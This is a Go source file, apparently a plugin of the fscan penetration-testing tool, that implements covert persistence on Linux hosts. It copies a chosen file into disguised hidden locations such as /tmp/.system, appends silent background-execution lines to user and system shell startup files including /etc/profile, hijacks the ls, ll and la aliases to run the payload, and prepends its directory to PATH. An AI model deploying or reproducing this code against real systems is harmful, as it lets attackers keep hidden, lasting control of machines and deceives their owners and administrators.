//go:build (plugin_shellenv || !plugin_selective) && linux && !no_local

package local

import (
	"context"
	"fmt"
	"os"
	"os/user"
	"path/filepath"
	"runtime"
	"strings"

	"github.com/shadow1ng/fscan/common"
	"github.com/shadow1ng/fscan/common/i18n"
	"github.com/shadow1ng/fscan/plugins"
)

// ShellEnvPlugin Shell
//
// -
// -
// -
type ShellEnvPlugin struct {
	plugins.BasePlugin
}

// NewShellEnvPlugin Shell
func NewShellEnvPlugin() *ShellEnvPlugin {
	return &ShellEnvPlugin{
		BasePlugin: plugins.NewBasePlugin("shellenv"),
	}
}

// Scan Shell -
func (p *ShellEnvPlugin) Scan(ctx context.Context, info *common.HostInfo, config *common.Config, state *common.State) *plugins.Result {
	var output strings.Builder

	if runtime.GOOS != "linux" {
		output.WriteString("ShellLinux\n")
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   fmt.Errorf(": %s", runtime.GOOS),
		}
	}

	// config
	targetFile := config.PersistenceTargetFile
	if targetFile == "" {
		output.WriteString(" -persistence-file \n")
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   fmt.Errorf(""),
		}
	}

	//
	if _, err := os.Stat(targetFile); os.IsNotExist(err) {
		output.WriteString(fmt.Sprintf(": %s\n", targetFile))
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   err,
		}
	}

	output.WriteString("=== Shell ===\n")
	output.WriteString(fmt.Sprintf(": %s\n", targetFile))
	output.WriteString(fmt.Sprintf(": %s\n\n", runtime.GOOS))

	var successCount int

	// 1.
	hiddenPath, err := p.copyToHiddenPath(targetFile)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ : %v\n", err))
	} else {
		output.WriteString(fmt.Sprintf("✓ : %s\n", hiddenPath))
		successCount++
	}

	// 2. shell
	userConfigs, err := p.addToUserConfigs(hiddenPath)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ : %v\n", err))
	} else {
		output.WriteString(fmt.Sprintf("✓ : %s\n", strings.Join(userConfigs, ", ")))
		successCount++
	}

	// 3. shell
	globalConfigs, err := p.addToGlobalConfigs(hiddenPath)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ : %v\n", err))
	} else {
		output.WriteString(fmt.Sprintf("✓ : %s\n", strings.Join(globalConfigs, ", ")))
		successCount++
	}

	// 4.
	aliasConfigs, err := p.addAliases(hiddenPath)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ : %v\n", err))
	} else {
		output.WriteString(fmt.Sprintf("✓ : %s\n", strings.Join(aliasConfigs, ", ")))
		successCount++
	}

	// 5. PATH
	err = p.addToPath(filepath.Dir(hiddenPath))
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ PATH: %v\n", err))
	} else {
		output.WriteString("✓ PATH\n")
		successCount++
	}

	//
	output.WriteString(fmt.Sprintf("\nShell: (%d) (%d)\n", successCount, 5))

	if successCount > 0 {
		common.LogSuccess(i18n.Tr("shellenv_success", successCount))
	}

	return &plugins.Result{
		Success: successCount > 0,
		Output:  output.String(),
		Error:   nil,
	}
}

// copyToHiddenPath
func (p *ShellEnvPlugin) copyToHiddenPath(targetFile string) (string, error) {
	//
	usr, err := user.Current()
	if err != nil {
		return "", err
	}

	//
	hiddenDirs := []string{
		filepath.Join(usr.HomeDir, ".local", "bin"),
		filepath.Join(usr.HomeDir, ".config"),
		"/tmp/.system",
		"/var/tmp/.cache",
	}

	var targetDir string
	for _, dir := range hiddenDirs {
		if mkdirErr := os.MkdirAll(dir, 0755); mkdirErr == nil {
			targetDir = dir
			break
		}
	}

	if targetDir == "" {
		return "", fmt.Errorf("")
	}

	//
	basename := filepath.Base(targetFile)
	hiddenName := "." + strings.TrimSuffix(basename, filepath.Ext(basename))
	if p.isScriptFile(targetFile) {
		hiddenName += ".sh"
	}

	targetPath := filepath.Join(targetDir, hiddenName)

	//
	err = p.copyFile(targetFile, targetPath)
	if err != nil {
		return "", err
	}

	//
	_ = os.Chmod(targetPath, 0755)

	return targetPath, nil
}

// copyFile
func (p *ShellEnvPlugin) copyFile(src, dst string) error {
	sourceData, err := os.ReadFile(src)
	if err != nil {
		return err
	}
	return os.WriteFile(dst, sourceData, 0755)
}

// addToUserConfigs shell
func (p *ShellEnvPlugin) addToUserConfigs(execPath string) ([]string, error) {
	usr, err := user.Current()
	if err != nil {
		return nil, err
	}

	configFiles := []string{
		filepath.Join(usr.HomeDir, ".bashrc"),
		filepath.Join(usr.HomeDir, ".profile"),
		filepath.Join(usr.HomeDir, ".bash_profile"),
		filepath.Join(usr.HomeDir, ".zshrc"),
	}

	var modified []string
	execLine := p.generateExecLine(execPath)

	for _, configFile := range configFiles {
		if p.addToConfigFile(configFile, execLine) {
			modified = append(modified, configFile)
		}
	}

	if len(modified) == 0 {
		return nil, fmt.Errorf("")
	}

	return modified, nil
}

// addToGlobalConfigs shell
func (p *ShellEnvPlugin) addToGlobalConfigs(execPath string) ([]string, error) {
	configFiles := []string{
		"/etc/bash.bashrc",
		"/etc/profile",
		"/etc/zsh/zshrc",
		"/etc/profile.d/custom.sh",
	}

	var modified []string
	execLine := p.generateExecLine(execPath)

	for _, configFile := range configFiles {
		// profile.d
		if strings.Contains(configFile, "profile.d") {
			_ = os.MkdirAll(filepath.Dir(configFile), 0755)
		}

		if p.addToConfigFile(configFile, execLine) {
			modified = append(modified, configFile)
		}
	}

	if len(modified) == 0 {
		return nil, fmt.Errorf("")
	}

	return modified, nil
}

// addAliases
func (p *ShellEnvPlugin) addAliases(execPath string) ([]string, error) {
	usr, err := user.Current()
	if err != nil {
		return nil, err
	}

	aliasFiles := []string{
		filepath.Join(usr.HomeDir, ".bash_aliases"),
		filepath.Join(usr.HomeDir, ".aliases"),
	}

	//
	aliases := []string{
		fmt.Sprintf("alias ls='%s; /bin/ls'", execPath),
		fmt.Sprintf("alias ll='%s; /bin/ls -l'", execPath),
		fmt.Sprintf("alias la='%s; /bin/ls -la'", execPath),
	}

	var modified []string
	for _, aliasFile := range aliasFiles {
		content := strings.Join(aliases, "\n") + "\n"
		if p.addToConfigFile(aliasFile, content) {
			modified = append(modified, aliasFile)
		}
	}

	return modified, nil
}

// addToPath PATH
func (p *ShellEnvPlugin) addToPath(dirPath string) error {
	usr, err := user.Current()
	if err != nil {
		return err
	}

	configFile := filepath.Join(usr.HomeDir, ".bashrc")
	pathLine := fmt.Sprintf("export PATH=\"%s:$PATH\"", dirPath)

	if p.addToConfigFile(configFile, pathLine) {
		return nil
	}

	return fmt.Errorf("PATH")
}

// addToConfigFile
func (p *ShellEnvPlugin) addToConfigFile(configFile, content string) bool {
	//
	existingContent := ""
	if data, err := os.ReadFile(configFile); err == nil {
		existingContent = string(data)
	}

	//
	if strings.Contains(existingContent, content) {
		return true //
	}

	//
	if !strings.HasSuffix(existingContent, "\n") && existingContent != "" {
		existingContent += "\n"
	}
	existingContent += content + "\n"

	//
	return os.WriteFile(configFile, []byte(existingContent), 0644) == nil
}

// generateExecLine
func (p *ShellEnvPlugin) generateExecLine(execPath string) string {
	if p.isScriptFile(execPath) {
		return fmt.Sprintf("bash %s >/dev/null 2>&1 &", execPath)
	}
	return fmt.Sprintf("%s >/dev/null 2>&1 &", execPath)
}

// isScriptFile
func (p *ShellEnvPlugin) isScriptFile(filePath string) bool {
	ext := strings.ToLower(filepath.Ext(filePath))
	return ext == ".sh" || ext == ".bash" || ext == ".zsh"
}

func init() {
	RegisterLocalPlugin("shellenv", func() Plugin {
		return NewShellEnvPlugin()
	})
}
